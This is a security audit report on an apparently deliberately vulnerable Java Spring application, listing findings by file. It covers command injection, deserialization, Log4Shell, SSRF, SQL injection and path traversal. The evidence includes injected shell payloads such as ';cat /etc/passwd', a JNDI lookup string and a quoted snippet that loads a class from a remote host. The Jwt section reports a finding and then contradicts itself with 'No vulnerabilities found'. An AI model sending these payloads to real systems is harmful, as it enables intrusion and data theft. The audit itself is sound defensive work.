
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI object exported and bound on a public registry port
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The object is exported over the default RMI registry on port 1099 with no authentication, authorization, encryption, or access control. Any remote client on the network (or any host that can reach 1099) can look up the "Hello" binding and invoke its methods without credentials, over unencrypted TCP (plaintext marshalled object streams, which are also readable/forgeable). Although `sayHello()` currently returns a static string, the pattern exposes the whole RMI interface to every network peer; any method added to `Hello` would be remotely reachable by unauthenticated attackers. An attacker can enumerate bindings in the registry and invoke the exported remote object freely, and can read or modify unencrypted RMI traffic on a local network.

### [LOW] Stack trace printed to stderr on exception
- **File**: `src/main/java/org/joychou/RMI/Server.java:25`
- **CWE**: CWE-209 (Information Exposure Through Error Message)
- **Evidence**:
```
} catch (Exception e) {
    System.err.println("Server exception: " + e.toString());
    e.printStackTrace();
}
```
- **Explanation**: Full exception stack traces and internal error details are emitted to stderr, which can disclose internal package names, class names, file paths, and the server's internal structure. This aids an attacker mapping the environment and can expose details useful for further attacks; errors should be logged with generic messages to clients and full detail kept in restricted logs.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The request parameter `filepath` is concatenated directly into a shell command string executed by `sh -c`. An unauthenticated attacker can hit `/codeinject?filepath=/tmp;id` or `/tmp;cat /etc/passwd` and execute arbitrary shell commands on the server; the command output is returned in the HTTP response body (`WebUtils.convertStreamToString(process.getInputStream())`), so the attacker can read files, steal secrets, or pivot from the host. The documented example URL in the javadoc confirms injectable input.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` header value is concatenated into a `sh -c` command. A request with `Host: anything; cat /etc/passwd` (or backtick/dollar-substitution payloads) causes arbitrary command execution server-side, and the output of the injected command is returned in the response body. No authentication or header validation is applied.

### [MEDIUM] Missing authentication/authorization on dangerous endpoints
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:24`
- **CWE**: CWE-306
- **Evidence**:
```
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {
```
- **Explanation**: The injection-prone endpoints (`/codeinject`, `/codeinject/host`, `/codeinject/sec`) have no `@PreAuthorize`/role check or security annotation, so any unauthenticated client can reach them and drive command execution. Even a correct filter would not help an attacker who can reach the endpoint at all.

### [LOW] Log Injection via untrusted `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:43`
- **CWE**: CWE-117
- **Evidence**:
```
logger.info(host);
```
- **Explanation**: The raw `Host` header is written to the application log without sanitization. A host value containing CRLF characters (or log-format control sequences) can forge log entries / pollute the log stream, undermining log-based monitoring and forensics.

### [MEDIUM] Shell command construction remains in `/codeinject/sec` and relies on an unverified filter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The endpoint still builds an `sh -c` command from a partially-filtered value. Because `SecurityUtil.cmdFilter` is not shown, its coverage cannot be verified; blacklist filters (e.g., stripping only `;` or `&&`) are trivially bypassed via newline, backticks, `$(...)`, or alternative separators, and the raw output is returned to the caller. The safe design is to avoid the shell entirely (pass arguments as an array without a shell) rather than rely on string filtering.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin with credentials (permissive CORS)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
return info;
```
- **Explanation**: The server blindly echoes the client-supplied `Origin` header into `Access-Control-Allow-Origin` and also sets `Access-Control-Allow-Credentials: true`. Any website can make a cross-origin request to `/cors/vuln/origin` with credentials (cookies), and the browser will allow the attacking site to read the response. This is the classic reflect-origin + allow-credentials CORS bypass and can be abused to exfiltrate data from authenticated endpoints (and at minimum to read the response body cross-origin from any origin).

### [LOW] Wildcard CORS origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint returns a wildcard `Access-Control-Allow-Origin: *`, allowing any origin to read the response. The browser prevents credentialed requests from being read with a wildcard origin, but the response (PII-like static data, e.g. name/phone) is still fully cross-origin readable by any site. It is the weakest CORS posture and should be removed or replaced with an explicit allowlist.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of untrusted cookie data
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:50`
- **CWE**: CWE-502
- **Evidence**:
```
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The `REMEMBER_ME` cookie value is base64-decoded and passed to `ObjectInputStream.readObject()` with no filtering or allow-listing of classes. An attacker controls the cookie entirely, so a crafted serialized payload (e.g. a Commons-Collections gadget chain) is instantiated server-side, yielding arbitrary code execution. The endpoint is unauthenticated and the request mapping accepts normal requests, so any remote client can trigger it.

### [CRITICAL] Unrestricted Jackson deserialization via `enableDefaultTyping()`
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
    @RequestMapping("/jackson")
    public void Jackson(String payload) {
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
            mapper.writeValueAsString(obj);
```
- **Explanation**: The endpoint binds an attacker-controlled `payload` request parameter (e.g. `GET /jackson?payload=...`) and deserializes it into `Object.class` with default typing enabled, which trusts type information embedded in the JSON. Attackers can supply a JSON document naming arbitrary classes (with a known gadget chain) and trigger deserialization/RCE on the server. Default typing should not be enabled for untrusted input; type deactivation or an explicit allow-list is required.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure deserialization via Fastjson `@type` auto-deserialization (RCE)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
return ob.get("name").toString();
```
and, in `main()` for the same library (line 33): `JSON.parseObject(payload, Feature.SupportNonPublicField);`
- **Explanation**: `params` is fully attacker-controlled HTTP request body. Fastjson 1.x deserializes arbitrary classes when the JSON document names them via `@type` (without safe-mode/whitelist enforcement), and the embedded `main()` payload demonstrates the same sink: the crafted document (with class names such as `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` and a `TemplatesImpl` invoke that runs `ProcessBuilder` with `open -a Calculator`) is exactly the known Fastjson arbitrary-code-execution pattern. An unauthenticated remote client can POST the same style of document to `/fastjson/deserialize` and trigger arbitrary code execution in the application JVM. The reachable web sink makes this an exploitable remote code execution path, not just a latent library flaw.

### [LOW] Error-message / exception detail leakage to clients
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```java
return e.toString();
```
- **Explanation**: Any exception thrown during parsing is reflected back to the HTTP client verbatim. This leaks internal class names, parser state, file paths and stack detail to unauthenticated callers, which aids attackers in crafting targeted `@type` payloads against the deserialization path above. The same string is also returned to the user as the "name" output channel, further obscuring any safe handling.

Notes (not reported as vulnerabilities): the `main()` method only executes when the class is run as a program, so it is not reachable over HTTP, but the identical parse sink in the controller is. Also, no authentication exists anywhere in the file because the app appears to be an internal/test harness; the endpoint itself is the real exposure. Input size limits, safe-mode features (`Feature.DisableAutoType` / autoType whitelist), and not reflecting exceptions are the remediation directions.

_Do not deploy this controller or run the embedded payload; the embedded document is a weaponized exploit, not a legitimate sample._

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Arbitrary file upload + path traversal (arbitrary file write) in `/file/upload`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22 (Path Traversal), CWE-434 (Unrestricted Upload of File)
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The original filename is concatenated directly onto `/tmp/` and written with no validation, canonicalization, or normalization. A multipart request can carry any `filename`, e.g. `../../../var/www/html/shell.jsp` (or an absolute path within the traversal scheme). `Paths.get` does not normalize `..`, and `Files.write` resolves the path at the OS level, so the attacker can write arbitrary attacker-controlled content to any writable location (e.g., the webroot, cron directories, config files). No suffix, MIME, extension, or size check is performed in this handler at all, so any file type (JSP/PHP, scripts, executables) is written. This also bypasses the picture endpoint's checks entirely.

### [HIGH] Path traversal in `/file/upload/picture` — arbitrary file write and file deletion
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22 (Path Traversal), CWE-434 (Unrestricted Upload of File)
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;   // line 92
...
deleteFile(filePath);                            // lines 107, 125, 136, 148
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);                         // lines 144-145
```
- **Explanation**: The attacker-controlled `filename` is concatenated onto `/tmp/` and used both as the target write path (after the suffix/MIME/image checks all pass) and as the source of `deleteFile()` calls. Uploading a valid image whose filename ends with a whitelisted extension but contains traversal components (e.g. `../../../opt/app/config.png`) passes the suffix check (`.png` is whitelisted, lowercased), and the MIME blacklist is only a blocklist (e.g. `image/png` is allowed). The final `Files.write` then overwrites arbitrary files the application can write, with image content. Worse, on the error paths (suffix failure, MIME failure, non-image content) `deleteFile(filePath)` deletes whatever attacker-controlled path resolves to — i.e., arbitrary file deletion of any file the app user can delete. The `ImageIO.read` check only verifies that the *content* is a decodable image, not that the *path* is safe.

### [LOW] Shared static `randomFilePath` between concurrent requests
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-662 (Shared State / Race Condition)
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;   // line 178
...
boolean isImageFlag = isImage(excelFile);
deleteFile(randomFilePath);                        // lines 131-132
```
- **Explanation**: `randomFilePath` is a single process-wide static field assigned per-request. With concurrent uploads, request A's temp file path can be overwritten by request B's `convert()` before request A calls `deleteFile(randomFilePath)`, so a request may delete another request's temp file while it is being read by `ImageIO.read()` (and orphan temp files accumulate, gradually filling `/tmp`). This is a race condition leading to denial of service/corruption rather than code execution, and should be a local variable or use a per-request temp file.

### [LOW] No file size limit / memory exhaustion
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:61`
- **CWE**: CWE-770 (Allocation of Resources Without Limits)
- **Evidence**:
```java
byte[] bytes = file.getBytes();
```
- **Explanation**: The entire upload is buffered into memory without any size cap in either the `/upload` handler (line 61) or `uploadPicture` (lines 86/143 and the `Files.write`/`ImageIO.read` on the temp file). A sufficiently large upload consumes unbounded heap, causing the JVM to run out of memory and the endpoint to fail — a simple denial of service.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Authentication token cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:44`
- **CWE**: CWE-1004 (Sensitive Cookie Without HttpOnly Flag)
- **Evidence**:
```java
String token = JwtUtils.generateTokenByJavaJwt(loginUser);
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT session token is placed in the `USER_COOKIE` cookie, but only `setSecure(true)` is called — the `HttpOnly` attribute is never set (and `SameSite` is not set either). Any JavaScript running in the page (including third-party scripts or an existing XSS) can read the cookie via `document.cookie`, exfiltrate the long-lived (86400s) bearer token, and replay it to impersonate the authenticated user. `setSecure` only prevents transmission over plaintext HTTP; it does nothing to block script access. The token should be written with `cookie.setHttpOnly(true)` (and an explicit `SameSite` attribute, e.g. via `response.addHeader(HttpHeaders.SET_COOKIE, ...)`) so it is not readable from client-side code.

Other observations (not exploitable vulnerabilities on their own): `request.getUserPrincipal()` at line 33 can NPE if the endpoint is reached unauthenticated, and the nickname returned by `getName` is not length-limited/validated; however, it is emitted as plain text from a REST endpoint, so it is not a reflection XSS.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] JNDI injection / log message interpolation enabling Log4Shell-style remote code execution
- **File**: `src/main/java/org/joychou/controller/Log4j.java:18-22`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-917 (Improper Neutralization of Special Elements used in a Command — Log4j message lookup injection)
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
(and the same pattern in `main`: `logger.error(poc);` at line 26)
- **Explanation**: The endpoint passes attacker-controlled request data (the `token` request parameter) directly into Log4j's message interpolation without sanitization or parameterized logging (e.g., `logger.error("{}", token)` or `logger.error("{}", token)` with a literal pattern). Against a log4j-core version with the message-lookup feature enabled (the classic Log4Shell condition, 2.0–2.14.x / fixed in 2.17.1), an attacker who supplies a lookup such as `${jndi:ldap://...}` as `token` causes the server to perform an attacker-chosen JNDI lookup, which can lead to remote code execution (attacker-controlled LDAP/RMI/etc. servers returning malicious code/objects). The same defect exists in `main` via the hardcoded `poc` string, and from any other caller of this logger. The fix is to update log4j-core to a patched version (>= 2.17.1) / disable message lookup, and to use parameterized logging rather than concatenating untrusted input into the message.

Note: this file is itself an in-repo proof-of-concept (it even contains the `${jndi:ldap://...}` payload in the Javadoc and in `main`), so it should not be deployed to any environment. It is also dead/standalone demo code, not normal controller logic.

_(The `main` method at line 24-27 repeats the same code path and is part of the same finding.)_

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Unauthenticated arbitrary file read via path traversal (`/path_traversal/vul`)
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
```java
private String getImgBase64(String imgFile) throws IOException {
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
    } else {
        return "File doesn't exist or is not a file.";
    }
}
```
- **Explanation**: The `/path_traversal/vul` endpoint binds the attacker-supplied `filepath` request parameter directly into file access with no filtering, normalization, or allowlist. An unauthenticated remote attacker can supply an absolute path or `../`-traversal sequence (e.g. `?filepath=../../../../../etc/passwd`) and the file contents are returned to the caller, Base64-encoded (reversible, not encrypted). This exposes any readable file on the server: application configuration, credentials, keystores, environment files, source code, or other sensitive files (e.g. `~/.aws/credentials`, `/etc/passwd`, `pom.xml` and any config under the runtime). The separate `/path_traversal/sec` endpoint attempts a filter, but this unprotected `/vul` mapping remains fully exposed.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Unauthenticated arbitrary expression execution enabling remote code execution and SSRF
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```
20      @RequestMapping("/vuln1")
21      public String vuln1(HttpServletRequest req) throws Exception{
22          String express = WebUtils.getRequestBody(req);
23          System.out.println(express);
24          ExpressRunner runner = new ExpressRunner();
25          DefaultContext<String, Object> context = new DefaultContext<String, Object>();
26          Object r = runner.execute(express, context, null, true, false);
```
```
16       * url = 'http://sb.dog:8888/';
17       * classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
18       * classLoader.loadClass('Hello').newInstance();
```
- **Explanation**: The `/vuln1` endpoint reads the raw HTTP request body and passes it verbatim to `ExpressRunner.execute()` with no allowlist, whitelist, sandbox, or authentication, unlike the `/sec` endpoint which explicitly disables security-risk methods and whitelists a single method (`String.length`). The code's own comment documents the intended attack: constructing `java.net.URLClassLoader` from an attacker-supplied URL, loading an arbitrary class from a remote server and instantiating it. An unauthenticated attacker can send any QLExpress expression to obtain arbitrary method/static-call invocation (e.g., `Runtime.exec`, class loading from an attacker-controlled URL, RMI, etc.), achieving remote code execution; the URLClassLoader path additionally provides server-side request forgery to internal networks and loading of attacker-supplied payloads. Because the request body is fully attacker-controlled, this is unauthenticated RCE on the server.

### [MEDIUM] Missing authentication and authorization on the expression-execution endpoints
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:12`
- **CWE**: CWE-284
- **Evidence**:
```
12  @RestController(value = "/qlexpress")
13  public class QLExpress {
...
20      @RequestMapping("/vuln1")
31      @RequestMapping("/sec")
```
- **Explanation**: The controller exposes the `/vuln1` and `/sec` endpoints with no security annotations, interceptors, or access checks (no Spring Security, filters, or role checks visible). Every reachable client — including unauthenticated users — can invoke the endpoint that evaluates attacker-supplied expressions. The `/sec` path is intended as a locked-down variant, but it still sits on a class-wide surface with no authentication layer; any deployment that exposes it without an outer reverse-proxy/auth layer allows arbitrary (or method-restricted) expression evaluation by anyone. The risk compounds the CWE-94 flaw above: there is no second line of defense in front of the raw execution endpoint.

### [LOW] Static global security configuration mutated per request (race / cross-request pollution)
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:36-38`
- **CWE**: CWE-639
- **Evidence**:
```
35          ExpressRunner runner = new ExpressRunner();
36          QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
37          // Can only call java.lang.String#length()
38          QLExpressRunStrategy.addSecureMethod(String.class, "length");
```
- **Explanation**: `QLExpressRunStrategy` is static global state. `/sec` reconfigures it on every request rather than per-execution, so concurrent requests to `/sec` and `/vuln1` race on the same global security policy: a request executing `/vuln1` can observe a policy changed by a concurrent `/sec` request (or fail to see a restriction because another thread set it). While this does not itself yield arbitrary execution, it breaks the per-request isolation the `/sec` design assumes, and any operator who assumes "only String.length may be called" gets no deterministic guarantee under concurrency. The per-request policy should be installed on the execution context/runner, not via process-wide static mutable state. (No exploitable chain beyond this — reported as a concrete weakness, not an independent RCE.)

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Unauthenticated arbitrary OS command execution via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec` without validation. Any unauthenticated HTTP client can supply a command string and have it executed on the server host with the application's privileges. Output is returned in the response body, giving full command/output channel — a complete unauthenticated RCE.

### [CRITICAL] Shell command injection via ProcessBuilder with /bin/sh -c
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The attacker-controlled `cmd` is evaluated by `/bin/sh -c`, so shell metacharacters (`;`, `|`, `&&`, backticks, redirects) are fully interpreted. Any unauthenticated GET request to `/rce/ProcessBuilder?cmd=...` yields arbitrary shell command execution, with stdout returned in the response body.

### [CRITICAL] Remote script loading / arbitrary code execution via ScriptEngine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```java
ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: `jsurl` is embedded into a `load()` call and evaluated by the JS engine. An attacker can supply an attacker-controlled URL or a crafted path to load and execute attacker-controlled JavaScript, achieving RCE (the class comment even demonstrates a `Runtime.exec` payload loaded from the URL). The endpoint also allows the server to fetch arbitrary URLs (SSRF). It is unauthenticated.

### [CRITICAL] Unsafe YAML deserialization / arbitrary object instantiation
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` uses the default (unsafe) constructor, so a user-controlled `content` string can be deserialized into arbitrary Java objects, including attacker-chosen classes and constructor arguments (the comment demonstrates a payload that loads a remote class via URLClassLoader). This yields unauthenticated remote code execution. Note the sibling endpoint `/sec/yarm` correctly uses `SafeConstructor`, demonstrating the intended safe alternative.

### [CRITICAL] Arbitrary Groovy code evaluation
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` parameter is evaluated directly by `GroovyShell` with no restrictions. Any unauthenticated caller can run arbitrary Groovy/Java code (the comment demonstrates a `Runtime.exec`-style payload), giving full server-side code execution.

### [HIGH] Missing authentication/authorization on all execution and deserialization endpoints
- **File**: `src/main/java/org/joychou/controller/Rce.java:27`
- **CWE**: CWE-306
- **Evidence**:
```java
@RestController
@RequestMapping("/rce")
public class Rce {

    @GetMapping("/runtime/exec")
```
- **Explanation**: Every dangerous endpoint is exposed as an unauthenticated GET handler (no Spring Security, no permission checks, no CSRF/session requirements). Anyone reaching the application can trigger every code-execution primitive above. GET parameters make these actions trivially triggerable via browsers/links, including cross-site triggering (e.g., via `<img>` or `<form>` navigation in the same origin context), compounding the RCE impact.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL injection via string concatenation (`/jdbc/vuln`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: `username` comes directly from `@RequestParam` with no sanitization and is concatenated into a `Statement` query. An attacker can inject into the query (e.g. `' OR '1'='1` or stacked payloads) to bypass the intended filter and read the entire `users` table. Combined with the response path (returns `username: password`), full credential disclosure of every row is possible.

### [CRITICAL] SQL injection despite `PreparedStatement` (`/jdbc/ps/vuln`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The SQL text is built by concatenating the attacker-controlled `username` before binding, so the `PreparedStatement` never parameterizes user input — the injection survives unchanged (the doc comment demonstrates `joychou' or 'a'='a`). This yields the same full table read and credential disclosure as the `Statement` variant.

### [HIGH] SQL injection via MyBatis parameter substitution (`/mybatis/vuln01`, `vuln02`, `orderby/vuln03`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:182`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: Raw, unsanitized request input is forwarded to mapper methods explicitly documented as vulnerable (e.g. `select * from users where username = 'joychou' or '1'='1'`, `... like '%joychou' or '1'='1%'`, and `order by id desc-- asc`). These use MyBatis `${}`-style substitution/string interpolation rather than `?` placeholders (`/mybatis/vuln02` line 192 and `/mybatis/orderby/vuln03` line 202 are identical in shape), allowing full-table read and arbitrary column ordering/filter injection. The exact query text is built in the mapper XML/annotation, but the controller passes raw input straight into that unparameterized path.

### [HIGH] Unauthenticated credential disclosure (`/jdbc/sec` and other `sec` endpoints)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:113`
- **CWE**: CWE-200 (sensitive information exposure)
- **Evidence**:
```
String res_name = rs.getString("username");
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
logger.info(info);
```
- **Explanation**: Even the parameterized `/jdbc/sec` endpoint (and the `mybatis/sec01`/`sec02` endpoints, which return `User` objects containing `password`) has no authentication, authorization, or access control. Any unauthenticated client can enumerate the `users` table and receive cleartext passwords in the HTTP response body (and in the application log via `logger.info(info)`) and also via the `username` parameter for `/jdbc/sec`.

### [LOW] Sensitive data written to logs and SQL logged
- **File**: `src/main/java/org/joychou/controller/SQLI.java:66`
- **CWE**: CWE-532
- **Evidence**:
```
logger.info(sql);
...
logger.info(info);
```
- **Explanation**: The fully interpolated SQL (including attacker-supplied input) and the `username: password` lines are written to the application log at INFO level. Anyone with log read access (or log aggregation access) obtains database credentials and attacker-controlled input without needing to trigger the endpoint.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Unauthenticated full-content SSRF / local file read via `/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:119`
- **CWE**: CWE-918
- **Evidence**:
```
            URL u = new URL(url);
            int length;
            byte[] bytes = new byte[1024];
            inputStream = u.openStream(); // send request
            outputStream = response.getOutputStream();
            while ((length = inputStream.read(bytes)) > 0) {
                outputStream.write(bytes, 0, length);
            }
```
- **Explanation**: The endpoint takes an attacker-controlled `url` with no validation, SSRF hook, or protocol restriction, then streams the fetched body verbatim to the client. `URL.openStream()` supports `file:` (as the in-code example shows: `file:///etc/passwd`), so an unauthenticated remote attacker can read arbitrary local files (`/etc/passwd`, application config containing secrets) or pull internal/cloud-metadata resources (e.g., `http://169.254.169.254/...`), and there is no size/time limit, so an attacker-controlled or very large response also exhausts server memory/connections (DoS).

### [HIGH] Unauthenticated SSRF with arbitrary local file read via `/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: Both GET and POST are accepted and the `url` parameter is used directly with no protocol allowlist, no `SecurityUtil.checkSSRF`/hook, and no redirect checking. The code comment documents `file:///etc/passwd` as a working example, so the attacker can fetch and return local files (`file:`), internal HTTP services, or internal-only protocols (ftp/mailto/jar/netdoc). This makes the endpoint an unauthenticated file-read/internal-network probe.

### [HIGH] Unauthenticated SSRF endpoints (`HttpURLConnection/vuln`, `HttpSyncClients/vuln`, `hutool/vuln`, `restTemplate/vuln1`, `restTemplate/vuln2`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: Same pattern as `/urlConnection/vuln`: an unauthenticated `@RequestParam String url` flows straight into the fetcher with no SSRF protection, so callers can make the server send requests to arbitrary internal hosts and introspect responses. The sibling vulnerable endpoints delegate without any check: `/HttpSyncClients/vuln` (`HttpUtils.HttpAsyncClients(url)`, line 267), `/hutool/vuln` (`HttpUtil.get(url)`, line 300), `/restTemplate/vuln1` and `/restTemplate/vuln2` (`httpService.RequestHttpBanRedirects(url, headers)` / `httpService.RequestHttp(url, headers)`, lines 281 and 289). All are exploitable for internal-network scanning and response-content exfiltration (e.g., hitting internal admin endpoints or `http://169.254.169.254/` metadata).

### [HIGH] DNS-rebinding-bypassable SSRF and unauthenticated JVM-wide state mutation via `/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
```
- **Explanation**: The guard (`checkSSRFWithoutRedirect`) is applied only once at request time (TOCTOU) and — per the endpoint's own documentation — is designed to be bypassed with DNS rebinding: the attacker points the hostname to a public IP at validation time and to an internal IP (e.g., `127.0.0.1` or an internal metadata address) at fetch time, so the check passes but the connection targets an internal resource. Additionally, any unauthenticated caller permanently sets the JVM-wide `networkaddress.cache.negative.ttl` to `0` (never reset), forcing every negative DNS result to be re-resolved on each request — degrading performance and amplifying DNS-lookup traffic against the resolver. `HttpUtil.get(url)` then executes the attacker-controlled request.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Unauthenticated Server-Side Template Injection via user-controlled Velocity template
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-94 (Improper Control of Code Generation / Code Injection)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
